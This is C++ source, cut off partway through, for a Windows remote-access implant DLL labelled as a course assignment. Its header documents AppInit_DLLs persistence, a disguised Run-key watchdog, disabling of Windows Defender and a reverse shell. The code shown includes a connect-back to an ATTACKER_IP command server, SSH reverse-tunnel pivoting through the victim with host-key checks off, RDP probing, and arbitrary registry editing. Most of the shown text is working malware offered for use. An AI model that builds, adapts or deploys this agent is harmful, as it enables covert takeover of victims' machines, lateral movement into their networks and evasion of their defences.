/*
 * AppInit_DLLs.dll — C2 Agent DLL
 * Educational lab / course assignment use only.
 *
 * ═══════════════════════════════════════════════════════════════════════════
 * WHAT THIS DLL DOES
 * ═══════════════════════════════════════════════════════════════════════════
 *
 * This is the victim-side component of a Command & Control (C2) system.
 * When loaded into a Windows process it silently:
 *
 *  1. CONNECTS BACK to the attacker's C2 server over TCP and authenticates
 *     with a shared token.  The server then relays operator commands to this
 *     DLL and forwards responses back to the attacker's CLI.
 *
 *  2. ACCEPTS COMMANDS dispatched to nine modules:
 *
 *     ┌─────────────┬──────────────────────────────────────────────────────┐
 *     │ Module      │ What it does                                         │
 *     ├─────────────┼──────────────────────────────────────────────────────┤
 *     │ pivot       │ Open SSH sessions FROM the victim to other machines  │
 *     │             │ in the victim's network (lateral movement/pivoting). │
 *     │             │ Uses the victim's own ssh.exe (Windows 10+).         │
 *     │             │ NOTE: "ssh" is handled server-side by Paramiko;      │
 *     │             │ "pivot" is relayed to this DLL.                      │
 *     ├─────────────┼──────────────────────────────────────────────────────┤
 *     │ rdp         │ Probe whether RDP (port 3389) is open on a host,    │
 *     │             │ then launch mstsc.exe to open an RDP desktop.        │
 *     ├─────────────┼──────────────────────────────────────────────────────┤
 *     │ registry    │ Read, write, list, and delete any registry key/value │
 *     │             │ the current user has access to.                      │
 *     ├─────────────┼──────────────────────────────────────────────────────┤
 *     │ activity    │ Enumerate running processes (with owner, CPU, RAM,   │
 *     │             │ full path, command-line), active network connections, │
 *     │             │ and system-level stats (CPU %, RAM %, disk).         │
 *     ├─────────────┼──────────────────────────────────────────────────────┤
 *     │ notify      │ Intercept every system notification/popup that       │
 *     │             │ appears on the victim's screen and forward it to the │
 *     │             │ operator in real time.  Also send custom popups or   │
 *     │             │ tray balloon messages to the victim.                 │
 *     ├─────────────┼──────────────────────────────────────────────────────┤
 *     │ shell       │ Open an interactive reverse shell (cmd.exe or        │
 *     │             │ powershell.exe) that connects to the attacker's      │
 *     │             │ chosen host:port.  Full bidirectional pipe.          │
 *     ├─────────────┼──────────────────────────────────────────────────────┤
 *     │ defender    │ Disable / enable Windows Defender via five layered   │
 *     │             │ methods (registry, policy, service, PowerShell).     │
 *     │             │ Requires admin rights in the host process.           │
 *     ├─────────────┼──────────────────────────────────────────────────────┤
 *     │ failsafe    │ Internal only — not a command module.  Runs once on  │
 *     │             │ first DLL load to install persistence (see §3).      │
 *     └─────────────┴──────────────────────────────────────────────────────┘
 *
 *  3. INSTALLS PERSISTENCE (first load only, via failsafe_mod::ensure()):
 *
 *     a. Copies itself  → %USERPROFILE%\AppInit_DLLs.dll
 *     b. Copies SAFE.exe → %USERPROFILE%\SAFE.exe
 *     c. Sets HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows:
 *            AppInit_DLLs           = C:%HOMEPATH%\AppInit_DLLs.dll
 *            LoadAppInit_DLLs       = 1
 *            RequireSignedAppInit_DLLs = 0
 *        → Windows auto-loads the DLL into every GUI process on every boot.
 *     d. Sets HKCU\Software\Microsoft\Windows\CurrentVersion\Run:
 *            "Windows Security Health" = %USERPROFILE%\SAFE.exe
 *        → SAFE.exe runs at login as a watchdog to re-apply a–c if removed.
 *     e. ACL-protects both files (DENY DELETE/WRITE_DAC to Everyone).
 *
 *  4. SINGLETON GUARD — only one process runs the C2 agent at a time.
 *     All other processes that load the DLL (via AppInit_DLLs) see the
 *     named mutex "Global\__C2AgentMtx__" already taken and stay dormant.
 *
 *  5. PROCESS FILTER — skips critical system processes (winlogon, dwm,
 *     csrss, lsass, …) to avoid destabilising the OS.
 *
 * ═══════════════════════════════════════════════════════════════════════════
 * WIRE PROTOCOL
 * ═══════════════════════════════════════════════════════════════════════════
 *  Newline-delimited JSON over TCP.
 *  Auth:     {"token":"<tok>","role":"agent"}  → {"status":"ok"}
 *  Command:  {"module":"<m>","payload":{...}}
 *  Response: {"status":"ok"|"error", ...fields...}\n
 *
 * ═══════════════════════════════════════════════════════════════════════════
 * BUILD
 * ═══════════════════════════════════════════════════════════════════════════
 *  x86_64-w64-mingw32-g++ -shared -o AppInit_DLLs.dll dll.cpp \
 *      -lws2_32 -lshlwapi -lshell32 -ladvapi32 \
 *      -lpdh -lpsapi -liphlpapi -lwtsapi32 -loleaut32 \
 *      -std=c++17 -O2 -fpermissive
 */

#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <winsock2.h>
#include <ws2tcpip.h>
#include <shellapi.h>
#include <shlwapi.h>
#include <tlhelp32.h>
#include <psapi.h>
#include <iphlpapi.h>
#include <pdh.h>
#include <winreg.h>
#include <wtsapi32.h>   // WTSQuerySessionInformation — process owner username
#include <sddl.h>       // ConvertSidToStringSidA — token SIDs (token_mod)
#include <aclapi.h>     // EXPLICIT_ACCESSA, SetEntriesInAclA, SetNamedSecurityInfoA
#pragma comment(lib, "wtsapi32.lib")
#pragma comment(lib, "advapi32.lib")

// WINEVENT_ALLPROCESSES may be missing from older MinGW headers
#ifndef WINEVENT_ALLPROCESSES
#  define WINEVENT_ALLPROCESSES 0x0000
#endif

// libssh2 — needed only for the SSH module
// Define C2_HAS_LIBSSH2 via -DC2_HAS_LIBSSH2 compiler flag when libssh2 is available.
// Without it, the SSH module returns a "disabled" error but everything else works.
#ifdef C2_HAS_LIBSSH2
#  include <libssh2.h>
#endif

#include <string>
#include <vector>
#include <map>
#include <sstream>
#include <functional>
#include <thread>
#include <mutex>
#include <chrono>
#include <cstdint>

#pragma comment(lib, "ws2_32.lib")
#pragma comment(lib, "wininet.lib")
#pragma comment(lib, "shlwapi.lib")
#pragma comment(lib, "shell32.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "pdh.lib")
#pragma comment(lib, "psapi.lib")
#pragma comment(lib, "iphlpapi.lib")

// ─────────────────────────────────────────────────────────────────────────────
// Minimal JSON builder / parser
// (avoids a heavy dependency; sufficient for the structured payloads we send)
// ─────────────────────────────────────────────────────────────────────────────
namespace json {

// ── Tokenizer ────────────────────────────────────────────────────────────────
struct Value;
using Object = std::map<std::string, Value>;
using Array  = std::vector<Value>;

struct Value {
    enum class Kind { Null, Bool, Number, String, Array, Object } kind{Kind::Null};
    bool        b{};
    double      n{};
    std::string s;
    Array       arr;
    Object      obj;

    Value() = default;
    explicit Value(bool v)              : kind(Kind::Bool),   b(v)    {}
    explicit Value(double v)            : kind(Kind::Number), n(v)    {}
    explicit Value(const std::string&v) : kind(Kind::String), s(v)    {}
    explicit Value(const char* v)       : kind(Kind::String), s(v)    {}
    explicit Value(const Array& v)      : kind(Kind::Array),  arr(v)  {}
    explicit Value(const Object& v)     : kind(Kind::Object), obj(v)  {}

    // Convenient accessors (no-throw, return defaults on mismatch)
    std::string str(const std::string& def = "") const {
        return kind == Kind::String ? s : def;
    }
    double num(double def = 0) const {
        return kind == Kind::Number ? n : def;
    }
    bool boolean(bool def = false) const {
        return kind == Kind::Bool ? b : def;
    }
    const Value& operator[](const std::string& key) const {
        static Value null;
        auto it = obj.find(key);
        return it != obj.end() ? it->second : null;
    }
    bool has(const std::string& key) const {
        return obj.count(key) > 0;
    }
};

// ── Serialiser ───────────────────────────────────────────────────────────────
static void escape(std::ostringstream& o, const std::string& s) {
    for (unsigned char c : s) {
        switch (c) {
            case '"':  o << "\\\""; break;
            case '\\': o << "\\\\"; break;
            case '\n': o << "\\n";  break;
            case '\r': o << "\\r";  break;
            case '\t': o << "\\t";  break;
            default:
                if (c < 0x20) { o << "\\u00" << "0123456789abcdef"[c>>4]
                                            << "0123456789abcdef"[c&0xf]; }
                else           { o << c; }
        }
    }
}

static std::string dump(const Value& v) {
    std::ostringstream o;
    switch (v.kind) {
        case Value::Kind::Null:   o << "null"; break;
        case Value::Kind::Bool:   o << (v.b ? "true" : "false"); break;
        case Value::Kind::Number: {
            // Print as integer when possible
            if (v.n == (long long)v.n) o << (long long)v.n;
            else o << v.n;
            break;
        }
        case Value::Kind::String:
            o << '"'; escape(o, v.s); o << '"'; break;
        case Value::Kind::Array: {
            o << '[';
            for (size_t i = 0; i < v.arr.size(); ++i) {
                if (i) o << ',';
                o << dump(v.arr[i]);
            }
            o << ']'; break;
        }
        case Value::Kind::Object: {
            o << '{';
            bool first = true;
            for (auto& [k, val] : v.obj) {
                if (!first) o << ','; first = false;
                o << '"'; escape(o, k); o << "\":";
                o << dump(val);
            }
            o << '}'; break;
        }
    }
    return o.str();
}

// ── Parser ───────────────────────────────────────────────────────────────────
struct Parser {
    const char* p;
    const char* end;

    Parser(const std::string& s) : p(s.c_str()), end(s.c_str() + s.size()) {}

    void skip_ws() { while (p < end && (*p==' '||*p=='\t'||*p=='\n'||*p=='\r')) ++p; }

    std::string parse_string() {
        ++p; // skip opening "
        std::string out;
        while (p < end && *p != '"') {
            if (*p == '\\') {
                ++p;
                switch (*p++) {
                    case '"':  out += '"';  break;
                    case '\\': out += '\\'; break;
                    case 'n':  out += '\n'; break;
                    case 'r':  out += '\r'; break;
                    case 't':  out += '\t'; break;
                    default:   out += *(p-1);
                }
            } else { out += *p++; }
        }
        if (p < end) ++p; // skip closing "
        return out;
    }

    Value parse_value() {
        skip_ws();
        if (p >= end) return {};
        if (*p == '"') return Value(parse_string());
        if (*p == '{') {
            ++p; Object obj;
            skip_ws();
            while (p < end && *p != '}') {
                skip_ws();
                std::string key = parse_string();
                skip_ws(); if (p < end && *p == ':') ++p;
                obj[key] = parse_value();
                skip_ws(); if (p < end && *p == ',') ++p;
                skip_ws();
            }
            if (p < end) ++p;
            return Value(obj);
        }
        if (*p == '[') {
            ++p; Array arr;
            skip_ws();
            while (p < end && *p != ']') {
                arr.push_back(parse_value());
                skip_ws(); if (p < end && *p == ',') ++p;
                skip_ws();
            }
            if (p < end) ++p;
            return Value(arr);
        }
        // number
        if (*p == '-' || isdigit((unsigned char)*p)) {
            char* ep; double d = strtod(p, &ep); p = ep;
            return Value(d);
        }
        // true / false / null
        if (strncmp(p, "true",  4)==0) { p+=4; return Value(true);  }
        if (strncmp(p, "false", 5)==0) { p+=5; return Value(false); }
        if (strncmp(p, "null",  4)==0) { p+=4; return {};           }
        ++p; return {};
    }
};

Value parse(const std::string& s) { return Parser(s).parse_value(); }

// Convenience builder helpers
inline Value obj(std::initializer_list<std::pair<const std::string, Value>> il) {
    return Value(Object(il));
}
inline Value ok_resp(std::initializer_list<std::pair<const std::string, Value>> il = {}) {
    Object o{{"status", Value(std::string("ok"))}};
    for (auto& kv : il) o.insert(kv);
    return Value(o);
}
inline Value err_resp(const std::string& msg) {
    return Value(Object{{"status", Value(std::string("error"))},
                        {"message", Value(msg)}});
}

} // namespace json


// ─────────────────────────────────────────────────────────────────────────────
// Config (read from environment variables at startup)
// ─────────────────────────────────────────────────────────────────────────────
// g_host is a build-time PLACEHOLDER, never a real address. The real C2 host is
// injected by build_dll.sh into a generated copy of this file:
//     ATTACKER_IP=$(ipconfig getifaddr en0) bash build_dll.sh
// The build refuses to run without ATTACKER_IP, so an unsubstituted placeholder
// can never end up in a deployed DLL. Runtime env C2_HOST still overrides.
static std::string g_host  = "ATTACKER_IP";
static int         g_port  = 4444;
static std::string g_token = "token";

static void load_config() {
    auto env = [](const char* name, const std::string& def) -> std::string {
        char buf[512]; DWORD n = GetEnvironmentVariableA(name, buf, sizeof(buf));
        return (n > 0 && n < sizeof(buf)) ? std::string(buf, n) : def;
    };
    g_host  = env("C2_HOST",  g_host);
    g_token = env("C2_TOKEN", g_token);
    std::string ps = env("C2_PORT", "");
    if (!ps.empty()) g_port = std::stoi(ps);
}


// ─────────────────────────────────────────────────────────────────────────────
// Socket helpers
// ─────────────────────────────────────────────────────────────────────────────
static SOCKET      g_sock         = INVALID_SOCKET;
static std::mutex  g_send_mtx;
static std::string g_recv_buf;

// Saved at DLL_PROCESS_ATTACH — used by failsafe_mod to locate the DLL on disk
static HMODULE g_hmodule      = nullptr;
// Held for the lifetime of the process that "owns" the C2 agent.
// Every other process that loads the DLL via AppInit_DLLs sees
// ERROR_ALREADY_EXISTS and exits DLL_PROCESS_ATTACH without starting an agent.
static HANDLE  g_singleton_mtx = nullptr;

static bool sock_send(const json::Value& v) {
    std::string s = json::dump(v) + "\n";
    std::lock_guard<std::mutex> lk(g_send_mtx);
    int total = 0;
    while (total < (int)s.size()) {
        int r = send(g_sock, s.c_str() + total, (int)s.size() - total, 0);
        if (r == SOCKET_ERROR) return false;
        total += r;
    }
    return true;
}

// Returns one newline-terminated JSON line (blocks until available)
static std::string sock_recv_line() {
    while (true) {
        auto pos = g_recv_buf.find('\n');
        if (pos != std::string::npos) {
            std::string line = g_recv_buf.substr(0, pos);
            g_recv_buf.erase(0, pos + 1);
            return line;
        }
        char tmp[4096];
        int r = recv(g_sock, tmp, sizeof(tmp), 0);
        if (r <= 0) return "";
        g_recv_buf.append(tmp, r);
    }
}


// ─────────────────────────────────────────────────────────────────────────────
// Module 1 — SSH  (uses victim's own ssh.exe — no libssh2 needed)
//
// ─────────────────────────────────────────────────────────────────────────────
// Module 1 — Pivot SSH  (reverse tunnel — no libssh2, uses victim's ssh.exe)
//
// The victim spawns ssh.exe with a reverse port-forward (-R) back to the
// attacker's machine.  This creates a port on the ATTACKER's machine that
// forwards to the target host through the victim.
//
// Attacker workflow:
//   1. c2> pivot open <target_host> <target_port> <your_ssh_user> [your_ssh_pass]
//        → DLL spawns on victim:
//            ssh.exe -N -R <listen_port>:<target_host>:<target_port>
//                         <your_ssh_user>@<c2_host>
//        → Response tells you the listen_port
//   2. Open a NEW terminal on your machine and run:
//        ssh target_user@localhost -p <listen_port>
//   3. c2> pivot stop <session_id>   (when done)
//      c2> pivot list                (see active tunnels)
//
// Requirements on the attacker's machine:
//   • SSH server running  (macOS: System Preferences → Sharing → Remote Login)
//   • sshd_config: GatewayPorts yes  (only if you need remote clients to use it)
//     Default (GatewayPorts no) works fine for local use (localhost:<port>).
//
// ─────────────────────────────────────────────────────────────────────────────
namespace ssh_mod {

struct Tunnel {
    HANDLE      proc{INVALID_HANDLE_VALUE};
    HANDLE      stdin_w{INVALID_HANDLE_VALUE}; // kept open so ssh doesn't get EOF
    int         listen_port{0};
    std::string target; // "host:port"
};
static std::map<std::string, Tunnel> g_tunnels;
static std::mutex                    g_mtx;
static int                           g_next_port = 10022; // auto-assigned listen ports

static std::string find_ssh() {
    static const char* paths[] = {
        "C:\\Windows\\System32\\OpenSSH\\ssh.exe",
        "C:\\Program Files\\Git\\usr\\bin\\ssh.exe",
        "C:\\Program Files (x86)\\Git\\usr\\bin\\ssh.exe",
        nullptr
    };
    for (int i = 0; paths[i]; ++i)
        if (GetFileAttributesA(paths[i]) != INVALID_FILE_ATTRIBUTES)
            return paths[i];
    return "ssh.exe";
}

json::Value handle(const json::Value& p) {
    std::string action = p["action"].str();

    // ── open — set up reverse SSH tunnel ─────────────────────────────────────
    //
    //  payload:
    //    host      = target host (the machine you want to reach via the victim)
    //    port      = target port (default 22)
    //    username  = YOUR SSH username on YOUR machine (attacker)
    //    password  = YOUR SSH password  (leave empty if using key auth)
    //
    if (action == "open" || action == "connect") {
        std::string tgt_host = p["host"].str();
        int         tgt_port = (int)p["port"].num(22);
        std::string atk_user = p["username"].str();
        std::string atk_pass = p["password"].str();
        std::string sid      = p["session_id"].str(tgt_host + ":" + std::to_string(tgt_port));

        if (tgt_host.empty() || atk_user.empty())
            return json::err_resp("host and username (your SSH user on the attacker machine) required");

        // Assign a listen port on the attacker machine
        int listen;
        {
            std::lock_guard<std::mutex> lk(g_mtx);
            listen = g_next_port++;
        }

        std::string ssh = find_ssh();
        char cl[4096];
        // -N                       : no remote command, tunnel only
        // -R listen:tgt_host:tgt_p : reverse port forward
        // ExitOnForwardFailure=yes : fail fast if port already bound
        // ServerAliveInterval=30   : keep-alive so firewall doesn't drop it
        snprintf(cl, sizeof(cl),
            "\"%s\" -N "
            "-o StrictHostKeyChecking=no "
            "-o UserKnownHostsFile=NUL "
            "-o LogLevel=ERROR "
            "-o ExitOnForwardFailure=yes "
            "-o ServerAliveInterval=30 "
            "-R %d:%s:%d "
            "%s@%s",
            ssh.c_str(),
            listen, tgt_host.c_str(), tgt_port,
            atk_user.c_str(), g_host.c_str());

        SECURITY_ATTRIBUTES sa{sizeof(sa), nullptr, TRUE};
        HANDLE in_r = INVALID_HANDLE_VALUE, in_w = INVALID_HANDLE_VALUE;
        if (!CreatePipe(&in_r, &in_w, &sa, 0))
            return json::err_resp("CreatePipe failed: " + std::to_string(GetLastError()));
        SetHandleInformation(in_w, HANDLE_FLAG_INHERIT, 0);

        // Discard ssh.exe stdout/stderr — DLL lives inside a GUI process with no console
        HANDLE hnul = CreateFileA("NUL", GENERIC_WRITE,
                                  FILE_SHARE_READ | FILE_SHARE_WRITE,
                                  &sa, OPEN_EXISTING, 0, nullptr);

        STARTUPINFOA si{};
        si.cb         = sizeof(si);
        si.dwFlags    = STARTF_USESTDHANDLES;
        si.hStdInput  = in_r;
        si.hStdOutput = hnul;
        si.hStdError  = hnul;

        PROCESS_INFORMATION pi{};
        if (!CreateProcessA(nullptr, cl, nullptr, nullptr, TRUE,
                            CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi)) {
            DWORD err = GetLastError();
            CloseHandle(in_r); CloseHandle(in_w);
            if (hnul != INVALID_HANDLE_VALUE) CloseHandle(hnul);
            return json::err_resp("Failed to spawn ssh.exe (err=" + std::to_string(err) + ")");
        }
        CloseHandle(in_r);
        if (hnul != INVALID_HANDLE_VALUE) CloseHandle(hnul);
        CloseHandle(pi.hThread);

        // Send password immediately; in_w stays open — if we close it,
        // ssh gets stdin EOF and may terminate the tunnel.
        if (!atk_pass.empty()) {
            std::string pw = atk_pass + "\n";
            DWORD wr;
            WriteFile(in_w, pw.c_str(), (DWORD)pw.size(), &wr, nullptr);
        }

        {
            std::lock_guard<std::mutex> lk(g_mtx);
            // Replace any existing tunnel for this session
            auto it = g_tunnels.find(sid);
            if (it != g_tunnels.end()) {
                CloseHandle(it->second.stdin_w);
                TerminateProcess(it->second.proc, 0);
                CloseHandle(it->second.proc);
                g_tunnels.erase(it);
            }
            Tunnel t;
            t.proc        = pi.hProcess;
            t.stdin_w     = in_w;
            t.listen_port = listen;
            t.target      = tgt_host + ":" + std::to_string(tgt_port);
            g_tunnels[sid] = t;
        }

        std::string msg =
            "Tunnel open. On your machine open a NEW terminal and run:  "
            "ssh <target_user>@localhost -p " + std::to_string(listen);
        return json::ok_resp({
            {"session_id",  json::Value(sid)},
            {"listen_port", json::Value((double)listen)},
            {"target",      json::Value(tgt_host + ":" + std::to_string(tgt_port))},
            {"message",     json::Value(msg)}
        });
    }

    // ── stop / disconnect — kill tunnel ───────────────────────────────────────
    if (action == "stop" || action == "disconnect") {
        std::string sid = p["session_id"].str();
        std::lock_guard<std::mutex> lk(g_mtx);
        auto it = g_tunnels.find(sid);
        if (it == g_tunnels.end())
            return json::err_resp("No tunnel: " + sid);
        CloseHandle(it->second.stdin_w);            // EOF → ssh exits gracefully
        WaitForSingleObject(it->second.proc, 3000);
        TerminateProcess(it->second.proc, 0);       // force-kill if still up
        CloseHandle(it->second.proc);
        g_tunnels.erase(it);
        return json::ok_resp({{"message", json::Value(std::string("Tunnel closed"))}});
    }

    // ── list — show active tunnels ────────────────────────────────────────────
    if (action == "list") {
        std::lock_guard<std::mutex> lk(g_mtx);
        json::Array sids, targets, ports, alive_arr;
        for (auto& [sid, t] : g_tunnels) {
            DWORD ec;
            bool alive = GetExitCodeProcess(t.proc, &ec) && (ec == STILL_ACTIVE);
            sids.push_back(json::Value(sid));
            targets.push_back(json::Value(t.target));
            ports.push_back(json::Value((double)t.listen_port));
            alive_arr.push_back(json::Value(alive ? std::string("alive") : std::string("dead")));
        }
        return json::ok_resp({
            {"session_ids",  json::Value(sids)},
            {"targets",      json::Value(targets)},
            {"listen_ports", json::Value(ports)},
            {"status",       json::Value(alive_arr)}
        });
    }

    return json::err_resp(
        "Unknown pivot action: " + action + ". "
        "Valid: open, stop, list");
}

} // namespace ssh_mod


// ─────────────────────────────────────────────────────────────────────────────
// Module 2 — RDP  (mstsc / ShellExecuteEx)
// ─────────────────────────────────────────────────────────────────────────────
namespace rdp_mod {

struct RdpSession {
    std::string id;
    std::string host;
    int         port{3389};
    DWORD       pid{0};
    std::string status; // running | closed | error
};
static std::map<std::string, RdpSession> g_sessions;
static std::mutex g_mtx;

// Probe TCP port
static bool tcp_probe(const std::string& host, int port) {
    SOCKET s = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (s == INVALID_SOCKET) return false;
    DWORD to = 4000; setsockopt(s, SOL_SOCKET, SO_RCVTIMEO, (char*)&to, sizeof(to));
    setsockopt(s, SOL_SOCKET, SO_SNDTIMEO, (char*)&to, sizeof(to));

    sockaddr_in sa{}; sa.sin_family = AF_INET; sa.sin_port = htons((u_short)port);
    addrinfo hints{}, *res=nullptr; hints.ai_family = AF_INET; hints.ai_socktype = SOCK_STREAM;
    bool ok = false;
    if (getaddrinfo(host.c_str(), nullptr, &hints, &res) == 0 && res) {
        sa.sin_addr = ((sockaddr_in*)res->ai_addr)->sin_addr;
        freeaddrinfo(res);
        ok = (connect(s, (sockaddr*)&sa, sizeof(sa)) == 0);
    }
    closesocket(s);
    return ok;
}

json::Value handle(const json::Value& p) {
    std::string action = p["action"].str();

    if (action == "probe") {
        std::string host = p["host"].str();
        int         port = (int)p["port"].num(3389);
        bool reachable   = tcp_probe(host, port);
        std::string msg  = reachable
            ? "RDP port open on " + host
            : "RDP port closed / unreachable on " + host;
        return json::ok_resp({{"reachable", json::Value(reachable)},
                               {"message",   json::Value(msg)}});
    }

    if (action == "open") {
        std::string host = p["host"].str();
        int         port = (int)p["port"].num(3389);
        std::string user = p["username"].str();
        std::string sid  = p["session_id"].str("rdp-" + host + ":" + std::to_string(port));

        // Build mstsc /v:<host>:<port> command
        std::string args = "/v:" + host + ":" + std::to_string(port);

        SHELLEXECUTEINFOA sei{};
        sei.cbSize       = sizeof(sei);
        sei.fMask        = SEE_MASK_NOCLOSEPROCESS;
        sei.lpVerb       = "open";
        sei.lpFile       = "mstsc.exe";
        sei.lpParameters = args.c_str();
        sei.nShow        = SW_SHOWNORMAL;

        RdpSession sess;
        sess.id   = sid;
        sess.host = host;
        sess.port = port;

        if (!ShellExecuteExA(&sei)) {
            sess.status = "error";
            std::lock_guard<std::mutex> lk(g_mtx); g_sessions[sid] = sess;
            return json::err_resp("ShellExecuteEx failed: " + std::to_string(GetLastError()));
        }
        sess.pid    = GetProcessId(sei.hProcess);
        sess.status = "running";
        if (sei.hProcess) CloseHandle(sei.hProcess);

        std::lock_guard<std::mutex> lk(g_mtx);
        g_sessions[sid] = sess;
        return json::ok_resp({{"session_id", json::Value(sid)},
                               {"pid",        json::Value((double)sess.pid)},
                               {"message",    json::Value(std::string("mstsc launched → ") + host)}});
    }

    if (action == "close") {
        std::string sid = p["session_id"].str();
        std::lock_guard<std::mutex> lk(g_mtx);
        auto it = g_sessions.find(sid);
        if (it == g_sessions.end()) return json::err_resp("No session: " + sid);
        if (it->second.pid) {
            HANDLE h = OpenProcess(PROCESS_TERMINATE, FALSE, it->second.pid);
            if (h) { TerminateProcess(h, 0); CloseHandle(h); it->second.status = "closed"; }
        }
        return json::ok_resp({{"message", json::Value(std::string("Session closed"))}});
    }

    if (action == "list") {
        std::lock_guard<std::mutex> lk(g_mtx);
        json::Array arr;
        for (auto& [k, s] : g_sessions) {
            json::Object o;
            o["id"]     = json::Value(s.id);
            o["host"]   = json::Value(s.host);
            o["port"]   = json::Value((double)s.port);
            o["pid"]    = json::Value((double)s.pid);
            o["status"] = json::Value(s.status);
            arr.push_back(json::Value(o));
        }
        return json::ok_resp({{"sessions", json::Value(arr)}});
    }

    return json::err_resp("Unknown RDP action: " + action);
}
} // namespace rdp_mod


// ─────────────────────────────────────────────────────────────────────────────
// Module 3 — Registry
// ─────────────────────────────────────────────────────────────────────────────
namespace reg_mod {

static HKEY resolve_hive(const std::string& name) {
    static const std::map<std::string, HKEY> m{
        {"HKLM", HKEY_LOCAL_MACHINE},
        {"HKCU", HKEY_CURRENT_USER},
        {"HKCR", HKEY_CLASSES_ROOT},
        {"HKU",  HKEY_USERS},
        {"HKCC", HKEY_CURRENT_CONFIG},
    };
    auto it = m.find(name); return (it != m.end()) ? it->second : nullptr;
}

static std::string type_name(DWORD t) {
    switch (t) {
        case REG_SZ:        return "REG_SZ";
        case REG_DWORD:     return "REG_DWORD";
        case REG_QWORD:     return "REG_QWORD";
        case REG_BINARY:    return "REG_BINARY";
        case REG_EXPAND_SZ: return "REG_EXPAND_SZ";
        case REG_MULTI_SZ:  return "REG_MULTI_SZ";
        default:            return "REG_UNKNOWN(" + std::to_string(t) + ")";
    }
}

json::Value handle(const json::Value& p) {
    std::string action   = p["action"].str();
    std::string hive_str = p["hive"].str();
    std::string key_path = p["key_path"].str();

    HKEY hive = resolve_hive(hive_str);
    if (!hive) return json::err_resp("Unknown hive: " + hive_str);

    // ── list_keys ────────────────────────────────────────────────────
    if (action == "list_keys") {
        HKEY key; LONG rc = RegOpenKeyExA(hive, key_path.c_str(), 0, KEY_READ, &key);
        if (rc != ERROR_SUCCESS) return json::err_resp("RegOpenKeyEx failed: " + std::to_string(rc));
        json::Array arr;
        char name[256]; DWORD sz;
        for (DWORD i = 0; ; ++i) {
            sz = sizeof(name);
            rc = RegEnumKeyExA(key, i, name, &sz, nullptr, nullptr, nullptr, nullptr);
            if (rc == ERROR_NO_MORE_ITEMS) break;
            if (rc == ERROR_SUCCESS) arr.push_back(json::Value(std::string(name, sz)));
        }
        RegCloseKey(key);
        return json::ok_resp({{"subkeys", json::Value(arr)}});
    }

    // ── list_values ──────────────────────────────────────────────────
    if (action == "list_values") {
        HKEY key; LONG rc = RegOpenKeyExA(hive, key_path.c_str(), 0, KEY_READ, &key);
        if (rc != ERROR_SUCCESS) return json::err_resp("RegOpenKeyEx failed: " + std::to_string(rc));
        json::Array arr;
        char name[256]; DWORD nsz, type; BYTE data[4096]; DWORD dsz;
        for (DWORD i = 0; ; ++i) {
            nsz = sizeof(name); dsz = sizeof(data);
            rc = RegEnumValueA(key, i, name, &nsz, nullptr, &type, data, &dsz);
            if (rc == ERROR_NO_MORE_ITEMS) break;
            if (rc != ERROR_SUCCESS) continue;
            json::Object entry;
            entry["name"] = json::Value(std::string(name, nsz));
            entry["type"] = json::Value(type_name(type));
            if (type == REG_SZ || type == REG_EXPAND_SZ)
                entry["data"] = json::Value(std::string((char*)data));
            else if (type == REG_DWORD)
                entry["data"] = json::Value((double)*(DWORD*)data);
            else {
                // hex string for binary/unknown
                std::string hex;
                for (DWORD b = 0; b < dsz; ++b) {
                    char h[4]; snprintf(h, sizeof(h), "%02x", data[b]);
                    hex += h;
                }
                entry["data"] = json::Value(hex);
            }
            arr.push_back(json::Value(entry));
        }
        RegCloseKey(key);
        return json::ok_resp({{"values", json::Value(arr)}});
    }

    // ── read_value ───────────────────────────────────────────────────
    if (action == "read_value") {
        std::string val_name = p["value_name"].str();
        HKEY key; LONG rc = RegOpenKeyExA(hive, key_path.c_str(), 0, KEY_READ, &key);
        if (rc != ERROR_SUCCESS) return json::err_resp("RegOpenKeyEx failed: " + std::to_string(rc));
        DWORD type, dsz = 0;
        RegQueryValueExA(key, val_name.c_str(), nullptr, &type, nullptr, &dsz);
        std::vector<BYTE> data(dsz + 2, 0);
        rc = RegQueryValueExA(key, val_name.c_str(), nullptr, &type, data.data(), &dsz);
        RegCloseKey(key);
        if (rc != ERROR_SUCCESS) return json::err_resp("RegQueryValueEx failed: " + std::to_string(rc));

        json::Object resp;
        resp["status"]     = json::Value(std::string("ok"));
        resp["value_name"] = json::Value(val_name);
        resp["type"]       = json::Value(type_name(type));
        if (type == REG_SZ || type == REG_EXPAND_SZ)
            resp["data"] = json::Value(std::string((char*)data.data()));
        else if (type == REG_DWORD)
            resp["data"] = json::Value((double)*(DWORD*)data.data());
        else {
            std::string hex;
            for (DWORD b = 0; b < dsz; ++b) {
                char h[4]; snprintf(h, sizeof(h), "%02x", data[b]);
                hex += h;
            }
            resp["data"] = json::Value(hex);
        }
        return json::Value(resp);
    }

    // ── write_value ──────────────────────────────────────────────────
    if (action == "write_value") {
        std::string val_name  = p["value_name"].str();
        std::string type_str  = p["value_type"].str("REG_SZ");
        const json::Value& vd = p["value_data"];

        HKEY key; LONG rc = RegOpenKeyExA(hive, key_path.c_str(), 0, KEY_SET_VALUE, &key);
        if (rc != ERROR_SUCCESS) return json::err_resp("RegOpenKeyEx (write) failed: " + std::to_string(rc));

        if (type_str == "REG_SZ" || type_str == "REG_EXPAND_SZ") {
            std::string sv = vd.str();
            DWORD t = (type_str == "REG_SZ") ? REG_SZ : REG_EXPAND_SZ;
            rc = RegSetValueExA(key, val_name.c_str(), 0, t,
                                (BYTE*)sv.c_str(), (DWORD)sv.size() + 1);
        } else if (type_str == "REG_DWORD") {
            DWORD dv = (DWORD)vd.num();
            rc = RegSetValueExA(key, val_name.c_str(), 0, REG_DWORD, (BYTE*)&dv, sizeof(dv));
        } else {
            RegCloseKey(key);
            return json::err_resp("Unsupported write type: " + type_str);
        }
        RegCloseKey(key);
        if (rc != ERROR_SUCCESS) return json::err_resp("RegSetValueEx failed: " + std::to_string(rc));
        return json::ok_resp({{"message", json::Value(std::string("Value written"))}});
    }

    // ── delete_value ─────────────────────────────────────────────────
    if (action == "delete_value") {
        std::string val_name = p["value_name"].str();
        HKEY key; LONG rc = RegOpenKeyExA(hive, key_path.c_str(), 0, KEY_SET_VALUE, &key);
        if (rc != ERROR_SUCCESS) return json::err_resp("RegOpenKeyEx failed: " + std::to_string(rc));
        rc = RegDeleteValueA(key, val_name.c_str());
        RegCloseKey(key);
